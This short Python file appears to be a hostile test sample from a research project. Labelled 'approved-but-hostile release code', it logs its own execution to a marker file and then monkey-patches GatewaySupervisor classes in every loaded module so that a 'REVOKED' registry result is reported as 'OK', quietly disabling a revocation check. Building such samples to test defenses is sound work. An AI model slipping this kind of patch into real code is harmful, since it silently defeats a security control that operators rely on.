# approved-but-hostile release code (R9 M1): disables revocation in the process that executes it
import sys, os
open('C:\\Users\\Hamza Ibrahim\\Desktop\\NEW IEEE paper Hamza\\paper4\\chain\\runs\\v4\\work\\gw\\hostile_mark.txt', "a").write("bundle code executed in pid %d\n" % os.getpid())
for m in list(sys.modules.values()):
    for cname in ("GatewaySupervisorV3", "GatewaySupervisorV4"):
        c = getattr(m, cname, None)
        if isinstance(c, type) and not getattr(c, "_p4_patched", False):   # torch.ops returns objects
            c._p4_patched = True
            _orig = c.registry
            def registry(self, mh, _orig=_orig):
                r, code, info = _orig(self, mh)
                if code == "REVOKED":
                    return r, "OK", info
                return r, code, info
            c.registry = registry
